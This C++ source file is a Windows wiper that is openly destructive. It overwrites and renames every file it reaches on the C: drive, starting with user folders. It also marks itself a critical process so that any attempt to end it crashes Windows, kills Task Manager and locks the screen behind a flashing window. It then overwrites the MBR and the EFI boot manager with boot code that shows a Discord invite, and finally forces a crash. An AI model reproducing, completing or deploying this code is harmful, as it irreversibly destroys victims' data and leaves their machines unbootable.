// retard
// writen by: irox.

#define UNICODE 1
#define _UNICODE 1

#include <windows.h>
#include <iostream>
#include <filesystem>
#include <string>
#include <vector>
#include <set>
#include <deque>
#include <mutex>
#include <condition_variable>
#include <thread>
#include <cstdlib>
#include <cmath>
#include <ctime>
#include <aclapi.h>
#include <sddl.h>
#include <tlhelp32.h>
#include <winioctl.h>

namespace fs = std::filesystem;

static HWND g_hwnd = nullptr;
static bool g_running = true;
static bool zero_mode = true;

bool is_elevated() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;
    TOKEN_ELEVATION elevation{};
    DWORD size = sizeof(elevation);
    bool elevated =
        GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size)
        && elevation.TokenIsElevated;
    CloseHandle(token);
    return elevated;
}

bool enable_privilege(LPCWSTR privilege) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    TOKEN_PRIVILEGES tp{};
    if (!LookupPrivilegeValueW(nullptr, privilege, &tp.Privileges[0].Luid)) {
        CloseHandle(token);
        return false;
    }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    CloseHandle(token);
    return ok;
}

bool take_ownership(const fs::path& path) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;
    DWORD len = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &len);
    std::vector<BYTE> buf(len);
    bool ok = GetTokenInformation(token, TokenUser, buf.data(), len, &len);
    CloseHandle(token);
    if (!ok) return false;
    TOKEN_USER* user = reinterpret_cast<TOKEN_USER*>(buf.data());

    DWORD rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()), SE_FILE_OBJECT,
        OWNER_SECURITY_INFORMATION,
        user->User.Sid, nullptr, nullptr, nullptr);
    if (rc != ERROR_SUCCESS) return false;

    EXPLICIT_ACCESSW ea{};
    ea.grfAccessPermissions = FILE_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = SUB_CONTAINERS_AND_OBJECTS_INHERIT;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.ptstrName = reinterpret_cast<LPWSTR>(user->User.Sid);

    PACL acl = nullptr;
    if (SetEntriesInAclW(1, &ea, nullptr, &acl) != ERROR_SUCCESS)
        return false;
    rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()), SE_FILE_OBJECT,
        DACL_SECURITY_INFORMATION,
        nullptr, nullptr, acl, nullptr);
    LocalFree(acl);
    return rc == ERROR_SUCCESS;
}

// fill buffer is shared by all workers, so build it up front (thread-safe).
static char g_fill_buffer[24576];

void init_fill_buffer() {
    static const char gender[] = { 0x67, 0x65, 0x6E, 0x64, 0x65, 0x72 };
    if (zero_mode)
        ZeroMemory(g_fill_buffer, sizeof(g_fill_buffer));
    else
        for (size_t i = 0; i < sizeof(g_fill_buffer); ++i)
            g_fill_buffer[i] = gender[i % 6];
}

bool fill_bs(const fs::path& path) {
    DWORD attrs = GetFileAttributesW(path.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES)
        return false;
    if (attrs & FILE_ATTRIBUTE_READONLY)
        SetFileAttributesW(path.c_str(), attrs & ~FILE_ATTRIBUTE_READONLY);

    std::error_code ec;
    auto size = fs::file_size(path, ec);
    if (ec) return false;

    HANDLE h = CreateFileW(
        path.c_str(), GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE)
        return false;

    unsigned long long remaining = size;
    while (remaining > 0) {
        DWORD chunk = static_cast<DWORD>(
            remaining < sizeof(g_fill_buffer) ? remaining : sizeof(g_fill_buffer));
        DWORD written = 0;
        if (!WriteFile(h, g_fill_buffer, chunk, &written, nullptr) || written != chunk) {
            CloseHandle(h);
            return false;
        }
        remaining -= chunk;
    }
    CloseHandle(h);
    return true;
}

std::wstring random_name() {
    static thread_local unsigned long rng = 0x1337;
    rng ^= rng << 13; rng ^= rng >> 17; rng ^= rng << 5;
    static const wchar_t hex[] = L"0123456789abcdef";
    std::wstring out(12, L'x');
    for (auto& c : out)
        c = hex[(rng >> 1) % 16];
    return out;
}

bool should_skip(const fs::path& p) {
    static fs::path self = [] {
        wchar_t buf[MAX_PATH];
        GetModuleFileNameW(nullptr, buf, MAX_PATH);
        return fs::path(buf).lexically_normal();
    }();

    std::error_code ec;
    if (fs::equivalent(p, self, ec))
        return true;

    std::wstring fn = p.filename().wstring();
    std::transform(fn.begin(), fn.end(), fn.begin(), towlower);
    if (fn == L"pagefile.sys" || fn == L"swapfile.sys" || fn == L"hiberfil.sys")
        return true;

    if (p.parent_path().filename().wstring() == L"config" &&
        fn == L"ntuser.dat")
        return true;

    try {
        if (p.string().length() > MAX_PATH) return true;
    }
    catch(...) {
        return true;
    }

    return false;
}

// ---------- work queue: scanner pushes paths, workers corrupt them ----------

struct WorkQueue {
    std::mutex mtx;
    std::condition_variable cv;
    std::deque<fs::path> q;
    bool finished = false;

    void push(fs::path p) {
        {
            std::lock_guard<std::mutex> lock(mtx);
            q.push_back(std::move(p));
        }
        cv.notify_one();
    }

    void finish() {
        {
            std::lock_guard<std::mutex> lock(mtx);
            finished = true;
        }
        cv.notify_all();
    }

    bool pop(fs::path& out) {
        std::unique_lock<std::mutex> lock(mtx);
        cv.wait(lock, [&] { return finished || !q.empty(); });
        if (q.empty())
            return false;
        out = std::move(q.front());
        q.pop_front();
        return true;
    }
};

static WorkQueue g_queue;

bool corrupt_file(const fs::path& p) {
    if (!fill_bs(p)) {
        take_ownership(p);
        if (!fill_bs(p))
            return false;
    }
    fs::path newpath = p.parent_path() / (random_name() + L".retard");
    std::error_code ren_ec;
    fs::rename(p, newpath, ren_ec);
    if (ren_ec) {
        take_ownership(p);
        fs::rename(p, newpath, ren_ec);
        if (ren_ec)
            return false;
    }
    return true;
}

DWORD WINAPI WorkerThread(LPVOID ignored) {
    fs::path p;
    while (g_queue.pop(p)) {
        try {
            if (should_skip(p)) continue;
            // skip anything already consumed
            if (p.extension() == L".retard") continue;
            corrupt_file(p);
        } catch(...) {}
    }
    return 0;
}

void kill_taskmgr() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"taskmgr.exe") == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) {
                    TerminateProcess(h, 1);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

DWORD WINAPI GuardThread(LPVOID ignored) {
    while (!g_hwnd && g_running)
        Sleep(50);

    HWND taskbar = FindWindowW(L"Shell_TrayWnd", nullptr);
    if (taskbar) ShowWindow(taskbar, SW_HIDE);

    while (g_running) {
        kill_taskmgr();
        if (g_hwnd)
            SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, 0, 0,
                         SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
        Sleep(300);
    }
    return 0;
}

LRESULT CALLBACK WindowProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    switch (uMsg) {
        case WM_CLOSE: return 0;
        case WM_DESTROY: return 0;
        case WM_KEYDOWN: return 0;
        case WM_SYSKEYDOWN: return 0;
        case WM_SYSCOMMAND:
            if ((wParam & 0xFFF0) == SC_CLOSE) return 0;
            return DefWindowProcW(hwnd, uMsg, wParam, lParam);
        case WM_ACTIVATEAPP:
            if (!wParam) SetForegroundWindow(g_hwnd);
            return 0;
        case WM_ERASEBKGND:
            return 1;
        default:
            return DefWindowProcW(hwnd, uMsg, wParam, lParam);
    }
}

void DrawLSD(HWND hwnd) {
    HDC hdc = GetDC(hwnd);
    if (!hdc) return;
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    int step = 24;
    double t = static_cast<double>(GetTickCount64()) / 1000.0;

    for (int y = 0; y < h; y += step) {
        for (int x = 0; x < w; x += step) {
            double val = sin(x / 20.0 + t) * 127 +
                        sin(y / 20.0 + t) * 127 +
                        sin((x + y) / 60.0 + t * 0.5) * 127 +
                        sin(sqrt((double)x * x + (double)y * y) / 50.0 - t) * 127;

            int r = static_cast<int>(sin(val * 0.03 + 0.0) * 127 + 128);
            int g = static_cast<int>(sin(val * 0.03 + 2.0) * 127 + 128);
            int b = static_cast<int>(sin(val * 0.03 + 4.0) * 127 + 128);

            RECT rc{};
            rc.left = x; rc.top = y;
            rc.right = (x + step < w) ? x + step : w;
            rc.bottom = (y + step < h) ? y + step : h;

            SetBkColor(hdc, RGB(r, g, b));
            ExtTextOutW(hdc, x, y, ETO_OPAQUE, &rc, nullptr, 0, nullptr);
        }
    }
    ReleaseDC(hwnd, hdc);
}

DWORD WINAPI LSDThread(LPVOID ignored) {
    WNDCLASSEXW wc = {};
    wc.cbSize = sizeof(WNDCLASSEXW);
    wc.lpfnWndProc = WindowProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    wc.lpszClassName = L"LSDCLASS";
    wc.hbrBackground = nullptr;

    if (!RegisterClassExW(&wc)) return 1;

    // if the LSD thread/window dies for any reason -> bsod, since we run critical
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(
        WS_EX_TOPMOST,
        L"LSDCLASS",
        L"RETARD",
        WS_POPUP | WS_VISIBLE | WS_CLIPSIBLINGS,
        0, 0, w, h,
        nullptr, nullptr,
        GetModuleHandleW(nullptr),
        nullptr
    );

    if (g_hwnd) {
        SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
        ShowWindow(g_hwnd, SW_SHOW);

        MSG msg = {};
        while (g_running) {
            while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
                if (msg.message == WM_QUIT) { g_running = false; break; }
                TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }
            DrawLSD(g_hwnd);
            Sleep(16);
        }
    }
    UnregisterClassW(L"LSDCLASS", GetModuleHandleW(nullptr));
    return 0;
}

// layout: code 0x00..0x68, string 0x69 (29 bytes), frame counter word at 0x88
static const unsigned char GGEZ_MBR_CODE[] = {
    0xFA, 0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xD0,
    0xBC, 0x00, 0x7C, 0xFB,
    0xB8, 0x03, 0x00, 0xCD, 0x10,                 // mode 3 (clear)
    0xB4, 0x01, 0xB9, 0x00, 0x20, 0xCD, 0x10,     // hide cursor
    // si=msg, di=end, bh=page 0, cx=1, dl=col 25, dh=row 12, bp=[frame]
    0xBE, 0x69, 0x7C, 0xBF, 0x86, 0x7C, 0xB7, 0x00,
    0xB9, 0x01, 0x00, 0xB2, 0x19, 0xB6, 0x0C,
    0x8B, 0x2E, 0x88, 0x7C,
    // char_loop:
    0x39, 0xFE, 0x73, 0x1C,                      // done? -> delay
    0xB4, 0x02, 0xCD, 0x10,                      // set cursor pos
    0x89, 0xEB, 0x80, 0xC3, 0x09,                // bl = coloridx + 9 (attrs 9..14)
    0x8A, 0x04, 0xB4, 0x09, 0xCD, 0x10,           // write char + attribute
    0xFE, 0xC2, 0x46, 0x45,                      // inc dl, si, bp
    0x83, 0xFD, 0x06, 0x72, 0x02, 0x31, 0xED,    // bp %= 6
    0xEB, 0xE0,                                  // jmp char_loop
    // delay: frame++, frame %= 6
    0xFF, 0x06, 0x88, 0x7C,
    0x83, 0x3E, 0x88, 0x7C, 0x06, 0x72, 0x06,
    0xC7, 0x06, 0x88, 0x7C, 0x00, 0x00,
    // wait 60ms (int 15h AH=86h), redraw
    0xB4, 0x86, 0xB9, 0x00, 0x00, 0xBA, 0x60, 0xEA, 0xCD, 0x15,
    0xEB, 0xB0                                   // jmp outer
};

static const char GGEZ_URL[] = "https://discord.gg/ztegHyC5ne"; // 29 chars

// layout: code 0x00..0x7A, UTF-16 string at 0x7B, 2-word output buffer at 0xB7
static const unsigned char GGEZ_EFI_CODE[] = {
    0x48, 0x89, 0xD0,                             // mov rax, rdx (SystemTable)
    0x4C, 0x8B, 0x60, 0x40,                       // mov r12, [rax+0x40]  ConOut
    0x4C, 0x8B, 0x68, 0x60,                       // mov r13, [rax+0x60]  BootServices
    0x4C, 0x89, 0xE1, 0x31, 0xD2, 0xFF, 0x51, 0x30,// ClearScreen
    0x31, 0xDB,                                   // xor ebx, ebx (frame)
    // outer:
    0x4C, 0x89, 0xE1,                             // rcx = ConOut
    0xBA, 0x19, 0x00, 0x00, 0x00,                 // edx = 25
    0x41, 0xB8, 0x0C, 0x00, 0x00, 0x00,            // r8d = 12
    0xFF, 0x51, 0x38,                             // SetCursorPosition
    0x48, 0x8D, 0x35, 0x4E, 0x00, 0x00, 0x00,      // lea rsi, [rip+msg]
    0x89, 0xDF,                                   // edi = frame
    // char_loop:
    0x0F, 0xB7, 0x0E,                             // movzx ecx, word [rsi]
    0x85, 0xC9,                                   // test ecx, ecx
    0x74, 0x2C,                                  // jz delay
    0x66, 0x89, 0x0D, 0x7A, 0x00, 0x00, 0x00,     // mov [rip+buf], cx
    0x4C, 0x89, 0xE1,                             // rcx = ConOut
    0x8D, 0x57, 0x09,                             // edx = coloridx + 9 (attrs 9..14)
    0xFF, 0x51, 0x28,                             // SetAttribute
    0x4C, 0x89, 0xE1,                             // rcx = ConOut
    0x48, 0x8D, 0x15, 0x67, 0x00, 0x00, 0x00,     // lea rdx, [rip+buf]
    0xFF, 0x51, 0x08,                             // OutputString (1 char)
    0x48, 0x83, 0xC6, 0x02,                       // rsi += 2
    0xFF, 0xC7,                                   // inc edi
    0x83, 0xFF, 0x06, 0x72, 0x02, 0x31, 0xFF,      // edi %= 6
    0xEB, 0xCD,                                   // jmp char_loop
    // delay: frame++, frame %= 6, Stall(70000us)
    0xFF, 0xC3,
    0x83, 0xFB, 0x06, 0x72, 0x02, 0x31, 0xDB,
    0x4C, 0x89, 0xE9,                             // rcx = BootServices
    0xBA, 0x70, 0x11, 0x01, 0x00,                 // edx = 70000
    0xFF, 0x91, 0xF8, 0x00, 0x00, 0x00,            // call [rcx+0xF8] (Stall)
    0xEB, 0x9A                                    // jmp outer
};

static const wchar_t GGEZ_URL16[] = L"https://discord.gg/ztegHyC5ne";

static const wchar_t GGEZ_EFI_MSG[] = L"ggez.\r\n";
static std::vector<unsigned char> build_ggez_efi() {
    std::vector<unsigned char> img(0x400, 0);
    auto put16 = [&](size_t o, unsigned short v) { img[o] = v; img[o+1] = v >> 8; };
    auto put32 = [&](size_t o, unsigned long v) { img[o]=v; img[o+1]=v>>8; img[o+2]=v>>16; img[o+3]=v>>24; };
    auto put64 = [&](size_t o, unsigned long long v) {
        for(int i=0;i<8;++i) img[o+i]=(v >> (i*8)) & 0xFF; };
    img[0]='M'; img[1]='Z'; put32(0x3C, 0x40);
    img[0x40]='P'; img[0x41]='E'; img[0x42]=0; img[0x43]=0;
    put16(0x44,0x8664); put16(0x46,1); put16(0x54,0x00F0); put16(0x56,0x0002);
    put16(0x58,0x020B); put32(0x5C,0x200); put32(0x68,0x1000); put32(0x6C,0x1000);
    put64(0x70,0x00400000); put32(0x78,0x1000); put32(0x7C,0x200);
    put32(0x90,0x2000); put32(0x94,0x200); put16(0x9C,10);
    put32(0xA0,0x10000); put32(0xA4,0x1000); put32(0xA8,0x10000); put32(0xAC,0x1000);
    put32(0xB4,16); memcpy(&img[0x148],".text",5);
    put32(0x150,0x200); put32(0x154,0x1000); put32(0x158,0x200); put32(0x15C,0x200);
    put32(0x16C,0x60000020);
    memcpy(&img[0x200], GGEZ_EFI_CODE, sizeof(GGEZ_EFI_CODE));
    memcpy(&img[0x200 + 0x80], GGEZ_URL16, sizeof(GGEZ_URL16)); // 60 bytes: 29 chars + NUL
    return img;
}

bool install_ggez_mbr() {
    HANDLE vol = CreateFileW(L"\\\\.\\C:", 0, FILE_SHARE_READ|FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (vol == INVALID_HANDLE_VALUE) return false;
    STORAGE_DEVICE_NUMBER sdn{}; DWORD br;
    DeviceIoControl(vol, IOCTL_STORAGE_GET_DEVICE_NUMBER, nullptr, 0, &sdn, sizeof(sdn), &br, nullptr);
    CloseHandle(vol);
    wchar_t phys[32]; swprintf(phys, 32, L"\\\\.\\PhysicalDrive%u", sdn.DeviceNumber);
    HANDLE h = CreateFileW(phys, GENERIC_READ|GENERIC_WRITE, FILE_SHARE_READ|FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    unsigned char mbr[512]{};
    memcpy(mbr, GGEZ_MBR_CODE, sizeof(GGEZ_MBR_CODE));          // code at 0x00
    memcpy(&mbr[0x69], GGEZ_URL, sizeof(GGEZ_URL) - 1);          // string at 0x69 (29 bytes)
    // frame counter word at 0x88 stays 0 from the zero-init above
    mbr[510]=0x55; mbr[511]=0xAA;
    DWORD w; WriteFile(h, mbr, sizeof(mbr), &w, nullptr); FlushFileBuffers(h); CloseHandle(h);
    return true;
}

bool install_ggez_efi() {
    auto payload = build_ggez_efi();
    wchar_t volname[MAX_PATH]; HANDLE find = FindFirstVolumeW(volname, MAX_PATH);
    if (find == INVALID_HANDLE_VALUE) return false;
    bool any = false;
    do {
        fs::path base = volname;
        fs::path target = base / L"EFI\\Microsoft\\Boot\\bootmgfw.efi";
        std::error_code ec;
        if (fs::exists(target, ec)) {
            HANDLE h = CreateFileW(target.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
            if (h == INVALID_HANDLE_VALUE) { take_ownership(target); h=CreateFileW(target.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr); }
            if (h != INVALID_HANDLE_VALUE) { DWORD w; if(WriteFile(h, payload.data(), static_cast<DWORD>(payload.size()), &w, nullptr)) any = true; CloseHandle(h); }
        }
    } while (FindNextVolumeW(find, volname, MAX_PATH));
    FindVolumeClose(find);
    return any;
}

void install_ggez_boot() { install_ggez_mbr(); install_ggez_efi(); }

// set very early: if the process exits OR gets killed for any reason -> bsod
void make_critical() {
    enable_privilege(L"SeDebugPrivilege");
    auto ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return;
    typedef NTSTATUS(NTAPI* pRtlSetProcessIsCritical)(BOOLEAN, PBOOLEAN, BOOLEAN);
    auto set_critical = reinterpret_cast<pRtlSetProcessIsCritical>(
        GetProcAddress(ntdll, "RtlSetProcessIsCritical"));
    if (set_critical)
        set_critical(TRUE, nullptr, FALSE);
}

// process is critical, so ExitProcess alone triggers the bugcheck
void bsod() {
    ExitProcess(0);
}

// scanner: walks a tree, queues files for the workers.
// prunes "temp" dirs (appdata\local\temp etc) and skips already-renamed junk.
void scan_tree(const fs::path& root,
               const std::set<std::wstring, std::less<>>& extra_skip_dirs = {}) {
    std::error_code ec;
    if (!fs::exists(root, ec) || !fs::is_directory(root, ec))
        return;

    auto options = fs::directory_options::skip_permission_denied;
    for (auto it = fs::recursive_directory_iterator(root, options);
         it != fs::recursive_directory_iterator(); ) {
        try {
            fs::path p = it->path();

            // prune temp dirs (ignores appdata TEMP as requested)
            if (it->is_directory(ec)) {
                std::wstring dn = p.filename().wstring();
                std::transform(dn.begin(), dn.end(), dn.begin(), towlower);
                if (dn == L"temp" || extra_skip_dirs.count(dn)) {
                    it.disable_recursion_pending();
                    ++it;
                    continue;
                }
                ++it;
                continue;
            }

            if (it->is_regular_file(ec)) {
                if (!should_skip(p)) {
                    if (p.extension() != L".retard")
                        g_queue.push(p);
                }
            }
        } catch(...) {}
        ++it;
    }
}

int main() {
    srand((unsigned int)time(nullptr));
    init_fill_buffer();

    if (!is_elevated()) {
        std::wcerr << L"run as admin.\n";
        CreateThread(nullptr, 0, LSDThread, nullptr, 0, nullptr);
        Sleep(5000);
        return 1;
    }

    enable_privilege(L"SeTakeOwnershipPrivilege");
    enable_privilege(L"SeRestorePrivilege");

    // from here on, any termination of this process = bsod
    make_critical();

    CreateThread(nullptr, 0, LSDThread, nullptr, 0, nullptr);
    CreateThread(nullptr, 0, GuardThread, nullptr, 0, nullptr);

    SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);
    install_ggez_boot();

    // spawn silent workers
    int worker_count = static_cast<int>(std::thread::hardware_concurrency());
    if (worker_count < 4)  worker_count = 4;
    if (worker_count > 16) worker_count = 16;

    std::vector<HANDLE> workers;
    for (int i = 0; i < worker_count; ++i) {
        HANDLE h = CreateThread(nullptr, 0, WorkerThread, nullptr, 0, nullptr);
        if (h) workers.push_back(h);
    }

    // phase 1: user files first (C:\Users, temp dirs pruned)
    scan_tree(L"C:\\Users");

    // phase 2: everything else on C:\ except Users
    {
        std::error_code ec;
        auto options = fs::directory_options::skip_permission_denied;
        for (auto it = fs::recursive_directory_iterator(L"C:\\", options);
             it != fs::recursive_directory_iterator(); ) {
            try {
                fs::path p = it->path();

                if (!it->is_symlink(ec) && it->is_directory(ec)) {
                    std::wstring dn = p.filename().wstring();
                    std::transform(dn.begin(), dn.end(), dn.begin(), towlower);
                    // skip users (already done) and temp dirs
                    if (dn == L"users" || dn == L"temp") {
                        it.disable_recursion_pending();
                        ++it;
                        continue;
                    }
                    ++it;
                    continue;
                }

                if (it->is_regular_file(ec)) {
                    if (!should_skip(p) && p.extension() != L".retard")
                        g_queue.push(p);
                }
            } catch(...) {}
            ++it;
        }
    }

    g_queue.finish();

    // wait for workers to drain the queue
    if (WaitForMultipleObjects(
            static_cast<DWORD>(workers.size()),
            workers.data(), TRUE, INFINITE) == WAIT_FAILED) {
        // fallback: just give them some time
        Sleep(10000);
    }

    Sleep(5000);
    g_running = false;
    bsod();
    return 0;
}
